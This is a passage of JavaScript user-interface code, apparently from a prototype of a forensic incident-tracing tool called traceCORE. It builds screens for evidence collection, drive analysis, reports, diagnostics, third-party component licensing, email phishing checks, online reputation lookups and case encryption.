      var plain = c.plain + (c.sys && !sysReady ? ' Sysinternals parts are skipped until linked in Settings › Components.' : '') + (c.needs && !s.fChecks[c.needs] ? ' Needs the raw NTFS copy.' : '');
      return { name: c.name, plain: plain, on: on, disabled: dis, nameStyle: 'font-weight: 600;' + (dis && !c.locked ? ' color: #8e8e93;' : ''), toggle: function () { var x = copy(s.fChecks); x[c.id] = !x[c.id]; self.setState({ fChecks: x }); } };
    });
    var usersOn = Object.keys(s.fUsers).filter(function (u) { return s.fUsers[u]; });
    var rangeOk = s.fTo >= s.fFrom;
    var fSummary = [
      ['Case', s.fCase + ' · collected by ' + s.examiner],
      ['Windows users', usersOn.join(', ') || 'none'],
      ['Period', fmtDate(s.fFrom) + ' ' + (s.fWhole ? '00:00' : s.fFromT) + ' – ' + fmtDate(s.fTo) + ' ' + (s.fWhole ? '23:59' : s.fToT)],
      ['Bank login log', s.fBank || 'none (RSA review off)'],
      ['Statements', s.fStm || 'none'],
      ['Checks', F_CHECKS.filter(function (c) { return !c.kit && s.fChecks[c.id]; }).length + ' core checks · ' + kitOn + ' toolkit modules'],
      ['MAIL EXPORT', 'only matching messages, read in place (mailbox not changed)'],
      ['Stages', fStages.length + ' stages']
    ].map(function (x) { return { k: x[0], v: x[1] }; });
    var fPreRows = s.fPre === 'done' ? [
      { level: 'PASS', pill: pill('green'), text: 'Administrator rights and the forensic toolkit fingerprints.' },
      { level: 'PASS', pill: pill('green'), text: 'Tool drive: exFAT, 112 GB free of 128 GB. Evidence is compressed as it is collected.' },
      { level: 'WARN', pill: pill('orange'), text: 'Smart App Control is in evaluation mode. Toolkit programs may be blocked; the run continues and records it.' }
    ].concat(sysReady ? [] : [{ level: 'WARN', pill: pill('orange'), text: 'Sysinternals tools are not linked. Logged-off user and signature checks will be skipped.' }]) : [];
    var fPreText = s.fPre === 'running' ? 'Preflight running …' : (s.fPre === 'done' ? 'Preflight: Ready (' + (sysReady ? 41 : 39) + ' passed, ' + fPreRows.filter(function (r) { return r.level === 'WARN'; }).length + ' warnings, 0 failed)' : 'Preflight: not run yet. It also runs automatically when you click "Run incident trace".');
    var elapsedMin = Math.round(s.fPct * 0.47);

    // ===== offline
    var OX = self.offModel ? self.offModel() : null, O_D = OX ? OX.drives : O_DRIVES;
    var oDrive = O_D.filter(function (d) { return d.id === s.oSel; })[0];
    var oDrives = O_D.map(function (d) {
      var on = s.oSel === d.id; var unlocked = !!s.oUnlocked[d.id] || !!d.unlocked;
      var st = d.tool ? ['TOOL DRIVE', 'gray'] : (d.bitlocker && !unlocked ? ['LOCKED', 'orange'] : (d.windows ? ['WINDOWS FOUND', 'green'] : ['NO WINDOWS', 'gray']));
      return { letter: d.letter, name: d.name, sub: d.bitlocker && unlocked ? d.sub + ' · unlocked · ' + d.windows : d.sub, state: st[0], pill: pill(st[1]), on: on, style: selRowStyle(on), pick: function () { self.setState({ oSel: d.id, oMsg: '', oUnlockOpen: false }); } };
    });
    var oCantUnlock = !(oDrive && oDrive.bitlocker && !s.oUnlocked[oDrive.id] && !oDrive.unlocked);
    var oSteps = O_STEPS.filter(function (x) { return (x.indexOf('browser') < 0 || (s.oBrowser && s.oEvid)) && (x.indexOf('health check') < 0 || s.oHealth) && ((x.indexOf('Copying') < 0) || s.oEvid) && (x.indexOf('security software') < 0 || s.oHealth) && (x.indexOf('deleted') < 0 || s.oDel); });
    var oStepIdx = Math.min(oSteps.length - 1, Math.floor(s.oProgress / (100 / oSteps.length)));
    var oFolder = 'E:\\Reports\\Offline_WORKSTATION-01_20261123-2148';
    var oResults = [['Saved on the tool USB', oFolder]];
    if (s.oEvid) { oResults.push(['Evidence copy', oFolder + '\\evidence (with SHA-256 for every file)']); }
    if (s.oHealth) { oResults.push(['Health check', oFolder + '\\HealthCheck_WORKSTATION-01.html and .pdf']); oResults.push(['Security software', 'Malwarebytes and Microsoft Defender installed (services enabled); on/off history from the copied logs']); }
    if (s.oDel) { oResults.push(['Deleted files', oFolder + '\\deleted-files (deleted-files.csv, recovered\\, update-activity.csv)']); }
    oResults.push(['Run log', oFolder + '\\run-log.txt']);
    if (OX && OX.result) { oResults = OX.result.rows; }

    // ===== what it checks
    var guide = GUIDE.map(function (g) {
      var open = s.guideOpen === g.title;
      return { title: g.title, open: open, sign: open ? 'Hide' : 'Show', items: g.items.map(function (t) { return { text: t }; }), toggle: function () { self.setState({ guideOpen: open ? '' : g.title }); } };
    });

    // ===== reports
    var REPORTS = [
      { type: 'health', kind: 'HEALTH', k: 'blue', title: 'IT health check · WORKSTATION-01', path: 'Reports\\Health\\WORKSTATION-01_20261121-2051', when: 'Nov 21, 8:51 PM', label: 'Open PDF' },
      { type: 'case', kind: 'CASE', k: 'green', title: 'Example Bank ACH Matter · timeline v6 (final)', path: 'Cases\\Example Bank ACH Matter\\published\\v6_20261123', when: 'Nov 23, 8:43 PM', label: 'Open PDF' },
      { type: 'fraud', kind: 'INCIDENT TRACE', k: 'orange', title: 'Incident trace · CASE-2026-0001', path: 'Reports\\Case_CASE-2026-0001_WORKSTATION-01 · report + 3 evidence ZIPs (142 MB)', when: 'Nov 9, 4:12 PM', label: 'Open report' },
      { type: 'fraud', kind: 'DELETED FILES', k: 'orange', title: 'Deleted files · CASE-2026-0001 · Nov 2 – Nov 5', path: 'Reports\\Case_CASE-2026-0001_WORKSTATION-01 · Evidence-03-collection.zip › deleted-files-v7.2', when: 'Nov 9, 4:12 PM', label: 'Open list' },
      { type: 'usage', kind: 'USAGE', k: 'blue', title: 'Usage timeline · user2 · Nov 1 – Nov 12', path: 'Reports\\Usage\\user2_20261101-20261112', when: 'Nov 12, 5:30 PM', label: 'Open summary' },
      { type: 'evidence', kind: 'EVIDENCE', k: 'gray', title: 'Evidence timeline · Example Bank records', path: 'Reports\\Evidence\\20261108-1415', when: 'Nov 8, 2:15 PM', label: 'Open PDF' },
      { type: 'logs', kind: 'RUN LOG', k: 'gray', title: 'Diagnostics_WORKSTATION-01_20261121-2104.zip', path: 'Reports\\_logs', when: 'Nov 21, 9:04 PM', label: 'Show in folder' }
    ];
    var repFilters = [['all', 'All'], ['health', 'Health'], ['usage', 'Usage'], ['evidence', 'Evidence'], ['case', 'Cases'], ['fraud', 'Incident traces'], ['logs', 'Run logs']].map(function (f) { return { label: f[1], on: s.repFilter === f[0], style: chip(s.repFilter === f[0]), go: function () { self.setState({ repFilter: f[0] }); } }; });
    var reports = REPORTS.filter(function (r) { return s.repFilter === 'all' || r.type === s.repFilter; }).map(function (r) { return { kind: r.kind, pill: pill(r.k), title: r.title, path: r.path, when: r.when, openLabel: r.label, open: function () { self.say(OTHER_NOTE + r.path + '.'); } }; });

    // ===== diagnostics
    var DX = self.dgModel ? self.dgModel() : null;
    var diagList = DX ? DX.items : DIAG.filter(function (d) { return !d.publicOnly || !sysReady; });
    var count = function (k) { return diagList.filter(function (d) { return d.key === k; }).length; };
    var diagFilters = (DX ? [['all', 'All ' + diagList.length]].concat(DX.cats) : [['all', 'All ' + diagList.length], ['access', 'Access denied ' + count('access')], ['blocked', 'Blocked ' + count('blocked')], ['notfound', 'Not found 6 (normal)'], ['missing', 'Missing tool ' + count('missing')], ['timeout', 'Timeout 0']]).map(function (f) { return { label: f[1], on: s.diagFilter === f[0], style: chip(s.diagFilter === f[0]), go: function () { self.setState({ diagFilter: f[0] }); } }; });
    var diagItems = diagList.filter(function (d) { return s.diagFilter === 'all' || d.key === s.diagFilter; }).map(function (d) { return { cat: d.cat, title: d.title, help: d.help, where: d.where, pill: pill(d.kind) }; });
    var env = DX ? DX.env.map(function (e) { return { k: e[0], v: e[1] }; }) : [['Windows', '11 Pro 24H2 · 26100.2605'], ['Administrator', 'Yes'], ['PowerShell', '5.1 · FullLanguage'], ['Execution policy', 'Process Bypass'], ['Defender', 'Real-time on'], ['Smart App Control', 'Evaluation'], ['Code signature', 'Valid · Elemental Enterprise'], ['Edition', internal ? 'Internal' : 'Public'], ['Started by', 'traceCORE.exe (signed launcher)'], ['Tool drive', 'E:\\ · exFAT · 212 GB free']].map(function (e) { return { k: e[0], v: e[1] }; });

    // ===== settings
    var setTabs = [['components', 'Components'], ['general', 'General'], ['online', 'Online lookups'], ['crypt', 'Case encryption'], ['itp', 'IT profiles'], ['licences', 'Licences']].map(function (t) { return { label: t[1], on: s.setTab === t[0], style: seg(s.setTab === t[0]), go: function () { self.setState({ setTab: t[0] }); } }; });
    function compState(c) {
      if (c.group === 'get') {
        if (internal) { return { text: 'INCLUDED (INTERNAL)', kind: 'blue' }; }
        if (s.linked[c.id]) { return { text: 'READY', kind: 'green' }; }
        if (s.dl >= 0 && s.dlFor === c.id) { return { text: 'DOWNLOADING', kind: 'blue' }; }
        return { text: 'NOT LINKED', kind: 'orange' };
      }
      if (c.group === 'inc') { return { text: 'INCLUDED', kind: 'green' }; }
      if (c.group === 'win') { return { text: 'ON THIS PC', kind: 'gray' }; }
      return { text: 'YOUR PC ONLY', kind: 'gray' };
    }
    var incCount = COMPONENTS.filter(function (c) { return c.group === 'inc'; }).length;
    var compGroups = [['get', 'GET FROM THE MAKER AND LINK'], ['inc', 'INCLUDED WITH traceCORE · ' + incCount], ['win', 'PROVIDED BY WINDOWS'], ['build', 'BUILD TOOLS (ONLY ON YOUR OWN PC)']].map(function (g) {
      return {
        title: g[1],
        items: COMPONENTS.filter(function (c) { return c.group === g[0]; }).map(function (c) {
          var on = s.comp === c.id; var st = compState(c);
          return { name: c.name, sub: c.usedBy, state: st.text, pill: pill(st.kind), on: on, style: selRowStyle(on), pick: function () { self.setState({ comp: c.id }); } };
        })
      };
    });
    var cSel = COMPONENTS.filter(function (c) { return c.id === s.comp; })[0];
    var cSt = compState(cSel);
    var internalWhy = { sysinternals: 'This internal edition includes the Sysinternals programs, already linked. The public edition leaves them out because Microsoft does not offer distribution licences; its users get them from Microsoft and link them here.', velociraptor: 'This internal edition includes Velociraptor, already linked, for Elemental Enterprise\'s own use. The public edition leaves it out because its AGPL licence requires shipping its source code.', libpff: 'This internal edition includes libpff, already linked. The public edition leaves it out because of its LGPL licence obligations.', bulk_extractor: 'This internal edition includes bulk_extractor, already linked, for Elemental Enterprise\'s own use. The public edition leaves it out because its GPL licence requires shipping its source code.' };
    var comp = { name: cSel.name, maker: cSel.maker, licence: cSel.licence, why: internal && cSel.group === 'get' ? internalWhy[cSel.id] : cSel.why, purpose: cSel.purpose, usedBy: cSel.usedBy, parts: cSel.parts || [], hasParts: !!(cSel.parts && cSel.parts.length), state: cSt.text, pill: pill(cSt.kind), terms: cSel.terms || '', termsName: cSel.termsName || 'licence terms', checkNote: cSel.checkNote || '' };
    var downloading = s.dl >= 0;
    var dlEnabled = s.accepted && !downloading && s.allowDl;
    var notices = COMPONENTS.filter(function (c) { return c.group === 'inc' || (c.group === 'get' && internal); }).map(function (c) { return { name: c.name, maker: c.maker, licence: c.licence }; });

    // ===== email check (prototype: the engine's sample reports)
    var eKey = s.ePasted2 ? 'pasted' : s.eSel;
    var eRep = (E_DATA[eKey] || E_DATA.phish)[s.eUpdated[eKey] ? 'on' : 'off'];
    var eSmallSeg = function (on) { return 'min-height: 26px; padding: 0 10px; border-radius: 999px; border: 0; font-size: 12px; font-weight: 600; ' + (on ? 'background: #ffffff; box-shadow: 0 1px 2px rgba(0,0,0,0.12);' : 'background: transparent; color: #3c3c43;'); };
    var eVals = Object.assign(eView(eRep, { s: s, self: self, net: !!s.eNet, updating: !!s.eUpdating, updPct: s.eUpdPct, copy: function (t) { self.say('Copied as safe text (it can\'t be clicked): ' + t.slice(0, 120) + (t.length > 120 ? '…' : '')); } }), {
      isEmail: s.screen === 'email', eChecking: s.eStage === 'checking', eReport: s.eStage === 'report',
      eSetPaste: function () { self.setState({ eStage: 'paste' }); },
      ePickEmpty: s.eStage === 'pick', ePasteMode: s.eStage === 'paste',
      eList: E_SAMPLE_IDS.map(function (id) { var r = E_DATA[id][s.eUpdated[id] ? 'on' : 'off']; var done = !!s.eChecked[id];
        return eListRow(r.Message.Subject, r.Message.FromAddress + ' · ' + r.File.Name, done ? r.Verdict.Level : '', done ? r.Verdict.Label : '', s.eStage === 'report' && s.eSel === id && !s.ePasted2, function () { self.eOpen(id, false); }); }),
      eTabs: [['checks', 'Checks'], ['msg', 'Message']].map(function (t) { var on = s.eTab === t[0]; return { label: t[1], on: on, go: function () { self.setState({ eTab: t[0] }); }, style: 'min-height: 40px; padding: 0 14px; border: 0; background: transparent; font-weight: 600; font-size: 14px; ' + (on ? 'color: #0a6cdb; box-shadow: inset 0 -2px 0 #0a6cdb;' : 'color: #3c3c43;') }; }),
      eTabChecks: s.eTab === 'checks', eTabMsg: s.eTab === 'msg',
      eNetOn: !!s.eNet, eNetOff: !s.eNet, eNetOnStyle: eSmallSeg(!!s.eNet), eNetOffStyle: eSmallSeg(!s.eNet), eShowNetToggle: true,
      eSetNetOn: function () { self.setState({ eNet: true }); }, eSetNetOff: function () { self.setState({ eNet: false }); },
      eBrowse: function () { self.say(OTHER_NOTE + 'a file picker for .eml and .msg files.'); },
      eOpenSaved: function () { self.say(OTHER_NOTE + 'a folder picker for a saved Email check report.'); },
      ePasted: s.ePasted, eSetPasted: set('ePasted'), ePasteErr: s.ePasteErr,
      eCheckPasted: function () { if (!/Received:|Authentication-Results:/i.test(self.state.ePasted)) { self.setState({ ePasteErr: 'These don\'t look like email headers – they need at least a Received or Authentication-Results line.' }); return; } self.setState({ ePasteErr: '' }); self.eOpen('pasted', true); },
      eFile: s.ePasted2 ? 'pasted headers' : eRep.File.Name, eBar: 'width: ' + s.ePct + '%; height: 8px; border-radius: 999px; background: #0a6cdb;',
      eSteps: E_STEPS.map(function (t, i) { var at = Math.floor(s.ePct / 20); var st = i < at ? 'done' : i === at ? 'now' : 'next';
        return { text: t, dot: dot(st === 'done' ? '#34c759' : st === 'now' ? '#0a6cdb' : '#c6c6c8'), style: st === 'next' ? 'color: #8e8e93;' : st === 'now' ? 'font-weight: 600;' : '' }; }),
      eBack: function () { self.setState({ eStage: 'pick' }); },
      eUpdate: function () { self.eUpdate(); },
      eSave: function () { self.say('Saved in Reports\\Email: report.html (opens in any browser), report.json and the original message.'); },
      eOpenHtml: function () { self.say(OTHER_NOTE + 'report.html in the browser.'); },
      eCopy: function () { self.say('Copied for a ticket: ' + eView(eRep, { s: s, self: self, copy: function () {} }).eSummary); },
      eKeys: function () { self.go('settings', { setTab: 'online' }); }
    });

    // ===== incident trace: email scope and case context
    var mailFrom = (function () { var d = Date.parse(s.fFrom); if (isNaN(d)) { return ''; } return new Date(d - 14 * 86400000).toISOString().slice(0, 10); })();
    var F_TOPICS = [['phish', 'Phishing', true], ['ato', 'Account takeover', true], ['bank', 'Banking and wires'], ['vendor', 'Vendor invoices'], ['payroll', 'Payroll and HR'], ['legal', 'Legal or subpoena'], ['escrow', 'Real estate or escrow']];
    var fVals = {
      fMailScope: mailFrom ? 'Email scan reads ' + fmtDate(mailFrom) + ' through ' + fmtDate(s.fTo) + ': the 2 weeks before the start date catch the set-up emails. Messages outside those dates are skipped and never copied.' : 'Set the dates first.',
      fTopicList: F_TOPICS.map(function (t) { var on = t[2] || !!s.fTopics[t[0]];
        return { label: t[1] + (t[2] ? ' · always on' : ''), on: on, toggle: function () { if (t[2]) { return; } var o = copy(self.state.fTopics); o[t[0]] = !o[t[0]]; self.setState({ fTopics: o }); },
          style: 'min-height: 36px; padding: 0 14px; border-radius: 999px; font-size: 13px; ' + (t[2] ? 'border: 0; background: #e3e3e8; color: #3c3c43;' : on ? 'border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'border: 1px solid #c6c6c8; background: #ffffff;') }; }),
      fBankOn: !!s.fTopics.bank, fBanks: s.fBanks, setFBanks: set('fBanks'), fApprovers: s.fApprovers, setFApprovers: set('fApprovers'), fPayees: s.fPayees, setFPayees: set('fPayees'),
      fPayAsk: ['Yes', 'No', 'Not sure'].map(function (v) { var on = s.fPayChange === v; return { label: v, pick: function () { self.setState({ fPayChange: v }); },
        style: 'min-height: 36px; padding: 0 16px; border-radius: 999px; ' + (on ? 'border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'border: 1px solid #c6c6c8; background: #ffffff;') }; })
    };

    // ===== settings: online lookups
    var OL_KEYS = [['vt', 'VirusTotal', 'Free key · 500 lookups a day', 'https://www.virustotal.com/gui/join-us', 'Reputation for links, domains and server addresses from about 90 security services. Only the address is sent – never the email or attachments.'],
      ['us', 'urlscan.io', 'Free key', 'https://urlscan.io/user/signup', 'Shows what a link\'s page looked like when someone else already scanned it – for example a fake Microsoft sign-in form – without traceCORE opening it.'],
      ['hibp', 'Have I Been Pwned', 'Paid key · account and verified-domain lookups', 'https://haveibeenpwned.com/API/Key', 'Used only in a case\'s Exposure screen, after the case allows lookups: one email address (or a domain you verified with HIBP) at a time, shown before it is sent. Never passwords. The breach catalogue itself needs no key.'],
      ['mx', 'MXToolbox', 'Free account · 64 DNS lookups a day', 'https://mxtoolbox.com/c/products/mxtoolboxapi', 'The same DNS checks you run by hand on mxtoolbox.com (SPF, DKIM, DMARC, MX), added to the report automatically. A free account allows 64 DNS lookups a day and no blocklist lookups – blocklists need a paid plan, so the free blocklist check is used instead. One email uses about 4 lookups, so roughly 15 emails a day. The count resets at midnight UTC (7 PM Eastern).']];
    var DEF_SOURCES = [['Elemental pack', 'Rules for tricks, known-good senders, Microsoft and Google app IDs', '1,240 rules', 'GitHub Releases · signed'],
      ['Phishing links', 'Recent phishing and malware links', '48,310', 'URLhaus (abuse.ch)'], ['Criminal server ranges', 'Networks run by criminals', '1,412', 'Spamhaus DROP'],
      ['Server owners', 'Address → hosting company', '512,000 ranges', 'iptoasn.com'], ['Popular domains', 'For look-alike checks', 'top 100,000', 'Tranco list'],
      ['Learned on this drive', 'Online lookups and case findings, kept so offline checks know them', '214', 'This drive']];
    // ===== clients › matters › cases (prototype: CM_CLIENTS; the app supplies the real tree through cmModel())
    var CMX = this.cmModel ? this.cmModel() : CM_CLIENTS;
    var cmAll = []; CMX.forEach(function (c) { c.matters.forEach(function (m) { m.cases.forEach(function (k) { cmAll.push({ c: c, m: m, k: k }); }); }); });
    var cmOpenX = cmAll.filter(function (x) { return x.k.id === s.cmOpen; })[0];
    var cmSelKind = s.cmSel.split(':')[0], cmSelId = s.cmSel.slice(2);
    var cmC = null, cmM = null, cmK = null;
    CMX.forEach(function (c) { if (cmSelKind === 'c' && c.id === cmSelId) { cmC = c; } c.matters.forEach(function (m) { if (cmSelKind === 'm' && m.id === cmSelId) { cmC = c; cmM = m; } m.cases.forEach(function (k) { if (cmSelKind === 'k' && k.id === cmSelId) { cmC = c; cmM = m; cmK = k; } }); }); });
    if (!cmC && CMX.length) { cmC = CMX[0]; cmSelKind = 'c'; }
    var cmEmpty = !CMX.length;
    var crCaseOn = !!(s.appCases && s.appCases.CryptOn);
    function crSize(n) { n = Number(n) || 0; return n >= 1e9 ? (Math.round(n / 1e8) / 10) + ' GB' : n >= 1e6 ? Math.round(n / 1e6) + ' MB' : Math.max(1, Math.round(n / 1e3)) + ' KB'; }
    function crTreeSub(k) { var st = k.crypt && k.crypt.State; var runs = k.runs.length + ' run' + (k.runs.length === 1 ? '' : 's');
      if (k.sealed) { return 'ENCRYPTED · ' + k.kind + ' · sealed'; } return (st ? 'ENCRYPTED · ' : (crCaseOn ? 'NOT ENCRYPTED · ' : '')) + k.kind + ' · ' + runs; }
    var cmTree = [], cmOI0 = (s.appCases && s.appCases.Open) || null;
    function tnode(key, depth, name, sub, icon) { var sel = s.cmSel === key || (cmSelKind === 'c' && cmC && key === 'c:' + cmC.id && !s.cmNew); var open = key === 'k:' + s.cmOpen;
      cmTree.push({ name: name, sub: sub, icon: ICONS[icon] || icon, iconColor: sel ? '#0a6cdb' : '#636366', sel: sel, pick: function () { self.setState({ cmSel: key, cmNew: '' }); },
        nameStyle: 'font-size: ' + (depth === 0 ? '15px; font-weight: 700;' : '14px; font-weight: 600;') + ' overflow: hidden; text-overflow: ellipsis; white-space: nowrap;' + (open ? ' color: #0a6cdb;' : ''),
        style: 'width: 100%; display: flex; align-items: center; gap: 10px; min-height: 48px; padding: 4px 16px 4px ' + (16 + depth * 20) + 'px; border: 0; text-align: left; ' + (sel && !s.cmNew ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }); }
    CMX.forEach(function (c) { tnode('c:' + c.id, 0, c.name, c.matters.length + ' matter' + (c.matters.length === 1 ? '' : 's'), 'M16 21v-2a4 4 0 0 0-4-4H6a4 4 0 0 0-4 4v2M9 7a4 4 0 1 0 0 .01M22 21v-2a4 4 0 0 0-3-3.9M16 3.1a4 4 0 0 1 0 7.8');
      c.matters.forEach(function (m) { tnode('m:' + m.id, 1, m.name, (m.period || 'no period set') + ' · ' + m.cases.length + ' case' + (m.cases.length === 1 ? '' : 's'), 'cases');
        m.cases.forEach(function (k) { tnode('k:' + k.id, 2, k.name, (k.id === s.cmOpen ? (cmOI0 && cmOI0.ReadOnly ? 'READ-ONLY' + (cmOI0.LockedBy && cmOI0.LockedBy.Computer ? ' · open on ' + cmOI0.LockedBy.Computer : '') + ' · ' : 'OPEN · ') : '') + crTreeSub(k), k.kind === 'Mailbox' || k.kind === 'Email' ? 'email' : 'offline'); }); }); });
    var nIn = cmM ? cmM.cases.filter(function (k) { return self.cmInOf(k); }).length : 0;
    var cmNewKind = s.cmNew || '';
    var lkP = s.lkPrompt || null, lkOther = !!(lkP && lkP.State === 'OtherComputer');
    var cmOI = (s.appCases && s.appCases.Open) || null, cmRo = !!(cmOI && cmOI.ReadOnly && cmK && cmK.id === s.cmOpen), cmLb = (cmOI && cmOI.LockedBy) || {};
    var cmSC = (s.appCases && s.appCases.StoreCheck && cmK && cmK.id === s.cmOpen && !cmRo) ? s.appCases.StoreCheck : null, cmSCItems = cmSC ? [].concat((cmSC.Check || {}).Items || []) : [];
    var cmSCWarn = cmSCItems.filter(function (i) { return i.Kind === 'warn'; }).length, cmSCFixed = cmSCItems.filter(function (i) { return i.Kind === 'fixed'; }).length, cmSCProb = cmSCItems.filter(function (i) { return i.Kind === 'problem'; }).length;
    var cmSCFrom = (cmSC && cmSC.From) ? cmSC.From : {}, cmSCOther = !!cmSCFrom.Computer && cmSCFrom.Computer !== String((s.appCases && s.appCases.Computer) || '').toUpperCase();
    var lkWho = function (u) { return String(u || '').split(String.fromCharCode(92)).pop(); };
    // 7.5 H2b-2: case encryption (case screen, unlock and encrypt dialogs, Settings > Case encryption)
    var crK = cmSelKind === 'k' && !cmNewKind ? cmK : null, crKC = (crK && crK.crypt) || {}, crKOpen = !!(crK && crK.id === s.cmOpen);
    var crProg = s.crProg && s.crProg.Busy ? s.crProg : null;
    var crSt = s.appCrypt || {}, crPhase = s.crKey ? 'key' : (crSt.On ? 'on' : 'off');
    var crPassOk = String(s.crPass || '').length >= 12 && (crSt.PassphraseSet || s.crPass === s.crPass2);
    var crFinOk = !!s.crStored && String(s.crLast6 || '').trim().length === 6;
    var ulP = lkP && lkP.Kind === 'unlock' ? lkP : null, ulOk = String(s.ulPass || '').length > 0 && !s.ulBusy;
    var ecP = s.ecPlan || null;
    var rcSealed = []; (this.cmModel ? this.cmModel() : []).forEach(function (c) { c.matters.forEach(function (m) { m.cases.forEach(function (k) { if (k.sealed) { rcSealed.push({ id: k.id, name: c.name + ' › ' + m.name + ' › ' + k.name }); } }); }); });
    var rcOk = !!s.rcCase && /^AGE-SECRET-KEY-1[0-9A-Za-z]+$/.test(String(s.rcKey || '').trim()) && !s.rcBusy;
    var crVals = {
      cmCaseBody: !!crK && !crK.sealed, cmSealedOn: !!(crK && crK.sealed),
      cmCryptChipOn: !!crK && (!!crKC.State || crCaseOn), cmCryptChip: crKC.State ? 'ENCRYPTED' : 'NOT ENCRYPTED',
      cmCryptChipStyle: 'font-size: 11px; font-weight: 600; padding: 2px 9px; border-radius: 999px; ' + (crKC.State ? 'background: #e8f1fc; color: #0a6cdb;' : 'background: #ececf0; color: #636366;'),
      cmSealedFacts: crK && crK.sealed ? [{ k: 'Sealed', v: (crKC.Sealed || '').slice(0, 16) + ' · ' + (crKC.Files || 0) + ' files, ' + crSize(crKC.Bytes) + ', all encrypted' }, { k: 'Readable while sealed', v: 'Its name and kind (for this list). File names, sizes, runs, findings and the custody log are encrypted.' }, { k: 'To open it', v: 'Open this case and enter the drive passphrase. Lost it? Settings › Case encryption › Use the recovery key.' }] : [],
      crBusyOn: !!crProg, crBusyHead: crProg ? (crProg.Action === 'seal' ? 'Sealing ' + (crProg.Case || 'the case') + '.' : 'Opening ' + (crProg.Case || 'the case') + '.') : '',
      crBusyText: crProg ? ' ' + String(crProg.Text || '') + ' · ' + Math.round(crProg.Pct || 0) + '%' : '', crBusyBar: 'height: 6px; border-radius: 999px; background: #0a6cdb; width: ' + (crProg ? Math.max(2, Math.min(100, crProg.Pct || 0)) : 0) + '%;',
      cmEncOpenOn: crKOpen && !crProg && (crKC.State === 'open' || crKC.State === 'sealing'), cmEncCanSeal: !(cmOI && cmOI.ReadOnly && cmOI.LockedBy && cmOI.LockedBy.Computer),
      cmEncOpenText: 'A plain working copy of this case is on the drive while it is open. Close the case to encrypt what changed and remove the plain copies.',
      cmSealNow: function () { self.cmCloseCase(); },
      cmLazyOn: crKOpen && !!(crKC.Lazy && [].concat(crKC.Lazy).length), cmLazy: [].concat(crKC.Lazy || []).map(function (z) { return { rel: z.Rel, size: crSize(z.Size), go: function () { self.crExpand(z.Rel); } }; }),
      cmPlainOn: crCaseOn && !!crK && !crK.sealed && !crKC.State && !cmRo, cmEncryptAsk: function () { self.ecAsk(cmM, crK); },
      ulOn: !!ulP, ulText: ulP ? 'This case is encrypted. The drive passphrase unlocks its key for this session; traceCORE forgets it when it closes.' : '',
      ulFacts: ulP ? [{ k: 'To decrypt', v: (ulP.Files || 0) + ' files, ' + crSize(ulP.Bytes) }, { k: 'Large evidence', v: 'Files over ' + crSize(ulP.LazyFrom || 2000000000) + ' stay encrypted until a step needs them' }] : [],
      ulPass: s.ulPass || '', ulSetPass: function (e) { self.setState({ ulPass: e.target.value, ulErr: '' }); }, ulErr: s.ulErr || '', ulOff: !ulOk,
      ulPStyle: ulOk ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;', ulSStyle: ulOk ? 'min-height: 44px; padding: 0 20px; border-radius: 999px; border: 1px solid #c6c6c8; background: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 20px; border-radius: 999px; border: 1px solid #c6c6c8; background: #ffffff; font-weight: 600; opacity: 0.4;', ulGoLabel: s.ulBusy ? 'Decrypting…' : 'Unlock and open',
      ulCancel: function () { if (!s.ulBusy) { self.setState({ lkPrompt: null, ulPass: '', ulErr: '' }); } }, ulGo: function () { if (ulOk) { self.crUnlock('write'); } }, ulRead: function () { if (ulOk) { self.crUnlock('readonly'); } },
      ecOn: !!ecP, ecTitle: ecP ? 'Encrypt ' + ecP.Name : '', ecErr: s.ecErr || '', ecOff: !ecP || !ecP.Enough || !!s.ecBusy, ecPStyle: ecP && ecP.Enough && !s.ecBusy ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;',
      ecFacts: ecP ? [{ k: 'Files', v: ecP.Files + ' files, ' + crSize(ecP.Bytes) + (ecP.Largest > 1e9 ? ' (largest ' + crSize(ecP.Largest) + ')' : '') }, { k: 'Time', v: 'about ' + Math.max(1, Math.round(ecP.Bytes / 3e7 / 60)) + ' minute' + (Math.round(ecP.Bytes / 3e7 / 60) > 1 ? 's' : '') + ' on this drive; the case is closed meanwhile' }, { k: 'Free space needed', v: crSize(ecP.NeedBytes) + ' while it runs (largest file twice)' + (ecP.FreeBytes ? ' · ' + crSize(ecP.FreeBytes) + ' free ' + (ecP.Enough ? '✓' : '– not enough') : '') }] : [],
      ecCancel: function () { if (!s.ecBusy) { self.setState({ ecPlan: null, ecErr: '' }); } }, ecGo: function () { if (ecP && ecP.Enough && !s.ecBusy) { self.ecRun(); } },
      stCrypt: s.setTab === 'crypt', crOff: crPhase === 'off', crKeyOn: crPhase === 'key', crOnOn: crPhase === 'on',
      crChip: crPhase === 'on' ? 'ON' : 'NOT SET UP', crChipStyle: 'font-size: 11px; font-weight: 600; padding: 2px 9px; border-radius: 999px; ' + (crPhase === 'on' ? 'background: #e5f4e4; color: #14501c;' : 'background: #ececf0; color: #636366;'),
      crPassFact: crSt.PassphraseSet ? 'The drive passphrase (the one for online lookup keys)' : 'A drive passphrase you choose now (12 characters or more)',
      crPass: s.crPass || '', crSetPass: function (e) { self.setState({ crPass: e.target.value, crErr: '' }); }, crPass2: s.crPass2 || '', crSetPass2: function (e) { self.setState({ crPass2: e.target.value, crErr: '' }); },
      crNeedPass2: !crSt.PassphraseSet, crPassAuto: crSt.PassphraseSet ? 'current-password' : 'new-password', crPassHint: crSt.PassphraseSet ? 'The drive passphrase' : '12 characters or more',
      crErr: s.crErr || '', crSetupOff: !crPassOk || !!s.crBusy, crSetupStyle: crPassOk && !s.crBusy ? 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600; opacity: 0.4;', crSetup: function () { if (crPassOk) { self.crSetupRun(); } },
